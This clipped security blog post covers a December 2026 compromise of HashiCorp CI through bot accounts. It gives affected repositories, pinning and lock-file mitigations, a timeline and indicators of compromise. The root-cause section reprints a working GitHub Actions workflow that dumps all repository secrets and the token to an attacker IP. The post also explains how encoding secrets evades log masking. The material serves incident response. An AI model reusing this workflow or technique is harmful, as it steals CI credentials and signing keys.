---
title: HashiCorp CI Breach Exposes Release Signing Keys (HCSEC-2026-64)
source: https://blog.ostorlab.co/hashicorp-ci-breach-signing-keys-hcsec-2026-64.html
source_host: blog.ostorlab.co
clip_date: 2026-12-09T02:37:10+08:00
trace_id: 567bdfb8-6042-41bb-95e5-3563b72bd006
content_hash: 4d93202a9d57225f3cfd67abd1497b68f55467a01e16c721dd5c1038fb2437f3
status: synced
tags: []
series: null
feed_source: Ostorlab·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 2
  succeeded: 2
  failed_urls: []
notion_page_id: 43075244-d011-818b-a704-d4f911677704
ioc:
  cves:
    - CVE-2026-145693
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

[Deep Dive](https://blog.ostorlab.co/category/deep-dive.html)

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/5fb2f38fb354c935.png)

## TL;DR

-   Two HashiCorp bot accounts pushed secret-stealing GitHub Actions workflows and Go tests to 12 repositories on 2026-12-05. Aikido published the technical analysis on 2026-12-07.
-   The stolen credentials include HashiCorp's production and staging release keys, the Signore signing service credentials and a Terraform Registry sync token. They sit on the path that builds, signs and publishes releases.
-   HashiCorp says it has found no evidence that published releases were compromised. Aikido found no malicious code in a release. No CVE is assigned, and the incident is not in CISA KEV as of 2026-12-08.
-   Pin Terraform providers with a committed lock file, stop automatic upgrades of HashiCorp products, and wait for HashiCorp to confirm the stolen keys are rotated. "How do I fix it?" gives the steps.

## Am I affected?

You are exposed if all of these conditions hold:

-   You use HashiCorp Vault, Consul, Packer, or the Terraform AWS, Google, Azure or HCP providers.
-   You install or upgrade those products from HashiCorp release channels or the Terraform Registry.
-   You have not pinned exact versions and you allow automatic upgrades.
-   Your build or deployment pipeline can reach the Terraform Registry or HashiCorp release hosts.

The risk is not a known-bad installed version. It is the next release. HashiCorp restricted new software releases while it investigates the activity, and it has not said that the stolen release keys are rotated. An installed version that HashiCorp published before 2026-12-05 is not known to be malicious. A release published after that date is the one to treat with suspicion.

Aikido describes the affected software as "installed hundreds of millions of times." BleepingComputer reports that HashiCorp has more than 4,800 customers, including 85% of Fortune 500 companies.

Aikido names the repositories the two bot accounts pushed to. The table separates the repositories where the report says credentials left the CI environment from those it only probed.

| Repository | Credentials left CI | What the report says |
| --- | --- | --- |
| hashicorp/vault | Yes | AWS CI keys, Artifactory credentials, a Consul licence and an elevated GitHub token |
| hashicorp/packer | Yes | AWS access key, secret key and role ARN used by acceptance tests |
| hashicorp/terraform-provider-aws | Yes | GitHub App private key, Slack, Jira and TeamCity credentials, HCP Vault OIDC token |
| hashicorp/terraform-provider-google | Yes | Release keys, Signore client credentials, GitHub tokens and a Registry sync token |
| hashicorp/terraform-provider-google-beta | Probed | Branch pushed; no credential exposure reported |
| hashicorp/terraform-provider-azurerm | Yes | Azure service principal certificate and password |
| hashicorp/terraform-provider-hcp | Highly likely | HCP service principal used by acceptance tests |
| hashicorp/consul | Probed | Branch pushed; no credential exposure reported |
| hashicorp/hcp | Probed | Branch pushed; no credential exposure reported |
| hashicorp/enos | Probed | Branch pushed; no credential exposure reported |
| hashicorp/go-discover | Probed | Branch pushed; no credential exposure reported |
| hashicorp/dev-portal | Yes | Vercel API token and team ID, CloudIDP preview deployment private key |

Check the versions and the lock file in every configuration you deploy:

```
terraform version
terraform providers
vault version
consul version
packer version
test -f .terraform.lock.hcl && echo "lock file present" || echo "no lock file"
```

`terraform providers` lists the providers and versions the current configuration selects. Run the other version commands inside the running container or on the host that runs the binary, not against an image you have not started. A configuration without `.terraform.lock.hcl` has no recorded checksums and is the one most exposed to a changed release.

## How do I fix it?

There is no patch to apply to Vault, Consul, Packer or the Terraform providers. HashiCorp's fix is to rotate the stolen credentials and keep new releases closed until that rotation is complete. Until then, pin what you run and hold upgrades.

1.  Commit `.terraform.lock.hcl` to every Terraform configuration. If the file is missing, run `terraform init` with the provider versions you already use, then commit the lock file. Do not run `terraform init -upgrade`.
2.  Disable automatic upgrades for HashiCorp providers, Vault, Consul and Packer. Turn off Dependabot or Renovate updates for those dependencies, and replace `latest` image tags with a fixed tag or digest.
3.  Hold new HashiCorp releases until HCSEC-2026-64 is updated with a confirmation that the exposed credentials are rotated.
4.  If you must install a release, use one published before 2026-12-05 and verify its checksums against the published `SHA256SUMS` file. A valid signature on a new release is not enough on its own while the signing keys are suspect.
5.  For Terraform, confirm that `terraform init` reports the versions in the lock file and does not select a newer provider.
6.  For Vault, Consul and Packer, stay on the installed version and keep the image or package digest recorded.

If you cannot hold upgrades, restrict egress from your CI runners and build hosts. Allow only the destinations in "How do I check if I was compromised?" and review the logs for a connection to them. That workaround limits the exfiltration path the published payloads used. It does not repair a release that was already signed with a stolen key, and it does not replace HashiCorp's credential rotation.

## What is the root cause?

The root cause is a compromise of HashiCorp's CI trust path, not a code flaw in Vault or Terraform. Two bot accounts with repository write access pushed branches that added workflows and Go tests, and the workflows ran with the repositories' secrets.

HashiCorp has not said how the bot accounts were compromised. Aikido's timeline starts at 13:59 UTC on 2026-12-05, when `hc-github-team-secure-vault-core` pushed `probe-6223-vault-31` to `hashicorp/vault`. The branch carried a workflow named `docs-check` that read eight named repository secrets and posted them to an `lhr.life` tunnel. The tunnel answered `ok`.

The workflow did not need to change the default branch. Each push trigger was scoped to its own branch, so a workflow on a `probe-*` branch ran on push without a review of the branch. Some workflow names looked routine, such as `docs-check` and `docs-link-check`; others, such as `probe6404` and `ci-exfil-17396`, did not hide their purpose.

This excerpt is adapted from the trimmed copy of the `probe6404` workflow that Aikido published. The part that matters is the environment and the destination:

```kotlin
name: probe6404
on:
  push:
    branches:
      - 'probe-6404-*'
permissions:
  id-token: write
  contents: read
jobs:
  exfil:
    runs-on: ubuntu-latest
    steps:
      - name: send
        env:
          SECRETS_JSON: ${{ toJSON(secrets) }}
          GHTOKEN: ${{ github.token }}
        run: |
          python3 - <<'PY'
          import os, json, urllib.request
          data = {
              'repo': os.environ.get('GITHUB_REPOSITORY'),
              'secrets': json.loads(os.environ.get('SECRETS_JSON', '{}')),
              'ghtoken': os.environ.get('GHTOKEN'),
          }
          urllib.request.urlopen(urllib.request.Request(
              'http://32.197.127.15:8443/secrets',
              data=json.dumps(data).encode(),
              headers={'Content-Type': 'application/json'}), timeout=40)
          PY
```

The `permissions` block requests an OIDC identity token. The payload also asked GitHub for OIDC tokens for `sts.amazonaws.com`, `api://AzureADTokenExchange` and a Google Cloud workload identity pool. Other variants also requested a token for HashiCorp's CI Vault. The job environment, the repository secrets and the GitHub token were serialised and sent to an address the actor controlled.

## How is it exploited?

The actor used the bot accounts, the branch push and the repository secrets in five stages.

1.  At 13:59 UTC on 2026-12-05, `hc-github-team-secure-vault-core` pushed the first probe branch to `hashicorp/vault`. The `docs-check` workflow read eight named secrets and posted them through an `lhr.life` tunnel.
2.  Over the next three hours, the same account pushed probe branches to `consul`, `hcp`, `enos`, `go-discover` and the AWS, Google, Google Beta, Azure and HCP Terraform providers. Each workflow trigger was scoped to its own branch.
3.  Where a branch workflow did not reach the secrets the actor wanted, the account opened a pull request so the repository's own test jobs ran a Go test file. `zz_probe_6404_test.go` in `azurerm` and `zz_probe_6582_test.go` in `hcp` collected the job environment as soon as the test binary started. Both pull requests were closed within minutes.
4.  At 14:21 UTC, a second bot account, `hashibot-web`, created empty `probe-6518-*` branches in `vault` and `consul`, then worked alone from 18:47 UTC. In `dev-portal` it replaced the preview-registration script with one that dumped the environment and ran the workflow with a `webhook.site` URL. In `packer` it printed the acceptance-test AWS credentials in hexadecimal to the job log.
5.  The payloads sent results to `32.197.127.15` on ports 8443 and 18739. They also used two `lhr.life` tunnels, five `webhook.site` addresses, and a workflow artifact with one-day retention. Some variants also wrote the values into the public job log as base64 or hexadecimal. GitHub masks an exact secret in a log, but it does not mask an encoded copy.

The report says some actions failed. HashiCorp's CI Vault refused connections from GitHub-hosted runners, so no Vault login succeeded. AWS rejected the role assumptions aimed at the `enos` workflow with `InvalidIdentityToken`. GitHub's suspicious-workflow detection held some `probe6404` runs, and the jobs aimed at self-hosted runners were cancelled. None of that changes the credentials that did leave.

## How does the attack flow?

A compromised bot account pushed a branch whose workflow ran with the repository's secrets, and the payload sent those secrets to an attacker-controlled address.

Compromised bot account

Push probe branch with a workflow

Push-triggered workflow runs with repository secrets

toJSON secrets and GitHub OIDC tokens

POST to 32.197.127.15, lhr.life and webhook.site

Release keys and Signore credentials stolen

A future release could be signed by the attacker

The missing check is at the first step: the bot account was trusted to push, and a branch-scoped workflow ran without a human review before it received the repository secrets.

## What can an attacker do?

With the stolen release keys, the Signore signing service credentials and the Terraform Registry sync token, an attacker could build, sign and publish a release of an affected project. Aikido calls those credentials "what an actor needs to build, sign and publish a release." The Vercel token could change download links and install instructions on the developer site.

The exposure is not limited to the release path. The stolen secrets also include cloud credentials for HashiCorp's own CI and acceptance tests. They include AWS access keys and a role ARN, an Azure service principal certificate and password, an HCP service principal, and a GitHub App private key. An HCP Vault OIDC token was also taken.

Those credentials could be used against HashiCorp's infrastructure. Aikido does not report that they were used.

The conditions are the validity of the credentials and the attacker's timing. The credentials must still be valid. HashiCorp must not have completed the rotation, and the attacker must publish before the release channel is trusted again.

Aikido found no malicious code on a default branch, a release branch, in a release or in a production deploy of the developer site at the time of writing. HashiCorp says it has not identified evidence that published community or enterprise releases were compromised.

## Why does the fix work?

The containment works because it removes the two things the attacker needs: valid signing credentials and a release channel that users will accept. HashiCorp restricted new releases and is rotating the affected credentials. Terraform's lock file protects the versions a user already has.

Terraform verifies a provider's signature and the checksums recorded in `.terraform.lock.hcl` when it installs a provider. The lock file records the exact version and hashes. A pinned configuration does not select a new version on its own.

A new malicious release would need a new version. A configuration that keeps its lock file and does not run `terraform init -upgrade` will not select it. A changed package under the same version would fail the recorded hash.

A signature alone is not enough while the signing keys are suspect. Aikido makes the same point. Its report says a valid signature on a new release is not enough, because signing credentials were among those taken. The release restriction prevents a new signature from being produced until HashiCorp rotates the keys.

The fix is complete only when HashiCorp confirms the rotation and lifts the release restriction. HashiCorp's bulletin says the investigation and validation are ongoing. Until an update says otherwise, hold new releases.

## How do I check if I was compromised?

No customer-side indicators of compromise have been published. The indicators in this section belong to HashiCorp's GitHub organisation and CI environment. They are useful for a mirror, a fork or a shared runner, not as proof that a customer installation was attacked.

-   Check whether you installed or upgraded Vault, Consul, Packer or a Terraform provider after 2026-12-05 13:59 UTC. If you did, treat that release as suspect until HashiCorp confirms the rotation.
-   Check the versions in every configuration with `terraform version`, `terraform providers`, `vault version`, `consul version` and `packer version`. Compare a provider version with its publication date on the Terraform Registry.
-   Search egress, proxy and DNS logs for `154.192.25.245`, `32.197.127.15`, `84.75.40.249`, `euploading.com` and `app.lhr.life`. HashiCorp published those five indicators in HCSEC-2026-64. Aikido adds `82.47.0.124` and several `webhook.site` paths.
-   If you mirror or fork a HashiCorp repository, check the audit log for the accounts `hc-github-team-secure-vault-core` and `hashibot-web`; branches matching `probe-[0-9]{4}-*`, `ci/preview-env-*`, `ci/envprobe-*` and `ci/awsex-*`; and the workflow names `docs-check`, `docs-link-check`, `probe6404`, `t1` to `t5`, `p7128` and `ci-exfil-17396`. The commits are unsigned and carry the author `Vault Automation <github-team-secure-vault-core@ibm.com>` or `62622282+hashibot-web@users.noreply.github.com`.
-   If you find a match, rotate every secret the release could reach. For a Terraform provider release, that includes the registry token and any cloud credentials used in the same pipeline.

A failed attempt may leave no trace. The absence of a hit is not proof that a release is genuine; it means the published indicators did not match.

## Timeline

-   2026-12-05 13:59 UTC: `hc-github-team-secure-vault-core` pushes the first probe branch to `hashicorp/vault`.
-   2026-12-05 14:21 UTC: `hashibot-web` creates empty probe branches in `vault` and `consul`; from 18:47 UTC it works alone.
-   2026-12-05: HashiCorp identifies potentially malicious activity in its CI systems and contains it.
-   2026-12-07: Aikido publishes its technical analysis of the stolen credentials.
-   2026-12-07 18:51 UTC: HashiCorp publishes HCSEC-2026-64 and restricts new releases.
-   2026-12-08: HashiCorp's investigation continues; no published release is known to be compromised.

![A two-event timeline from the first probe branch to HashiCorp's security bulletin](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/1717cc3ea6a73572.svg "Figure 1: The first malicious branch and the HCSEC bulletin. Source: Aikido and HCSEC-2026-64, checked December 8, 2026")

Figure 1: The first malicious branch and the HCSEC bulletin. Source: Aikido and HCSEC-2026-64, checked December 8, 2026

## FAQ

### Is this a vulnerability in Vault or Terraform?

No. It is a compromise of HashiCorp's CI systems and the credentials used to build, sign and publish releases. No CVE is assigned, and the software itself has no reported code flaw in this incident.

### Were any published releases compromised?

HashiCorp says it has not identified evidence that published community or enterprise releases were compromised. Aikido found no malicious code on a default branch, a release branch, in a release or in a production deploy of the developer site. The risk is the next release, not a known-bad one.

### Which products should I hold?

Vault, Consul, Packer and the Terraform AWS, Google, Azure and HCP providers. Aikido also names the Google Beta provider, HCP, enos and go-discover as repositories that received probe branches. The developer site's Vercel token was taken too, so check an install command from the developer site against another source before you run it.

### What should I do if I use automatic upgrades?

Disable automatic upgrades for HashiCorp products and providers, commit the Terraform lock file, and keep the current versions. Do not adopt a new release until HashiCorp confirms that the exposed credentials are rotated.

### Is there a CVE or a CISA KEV entry?

No CVE is assigned. The incident is not in the CISA Known Exploited Vulnerabilities catalog as of 2026-12-08; the newest addition to that catalog is CVE-2026-145693 on 2026-12-07.

### How were the bot accounts compromised?

HashiCorp has not said. The bulletin says the investigation is ongoing and that it is assessing unauthorized access to the credentials used in build, signing and distribution.

## References

-   HashiCorp, "HCSEC-2026-64 - Security Update Regarding HashiCorp CI Systems", published 2026-12-07 (checked December 8, 2026): https://discuss.hashicorp.com/t/hcsec-2026-64-security-update-regarding-hashicorp-ci-systems/78844
-   Aikido Security, "Stolen HashiCorp release keys put Terraform and Vault users at risk", published 2026-12-07 (checked December 8, 2026): https://www.aikido.dev/blog/stolen-hashicorp-release-keys-users-at-risk
-   BleepingComputer, "HashiCorp GitHub breach exposes keys used to publish software", published 2026-12-07 (checked December 8, 2026): https://www.bleepingcomputer.com/news/security/hashicorp-github-breach-exposes-keys-used-to-publish-software/
-   HashiCorp, "Terraform dependency lock file", documentation (checked December 8, 2026): https://developer.hashicorp.com/terraform/language/files/dependency-lock
-   Terraform Registry (checked December 8, 2026): https://registry.terraform.io/
-   CISA, Known Exploited Vulnerabilities catalog, newest addition CVE-2026-145693 on 2026-12-07 (checked December 8, 2026): https://www.cisa.gov/known-exploited-vulnerabilities-catalog
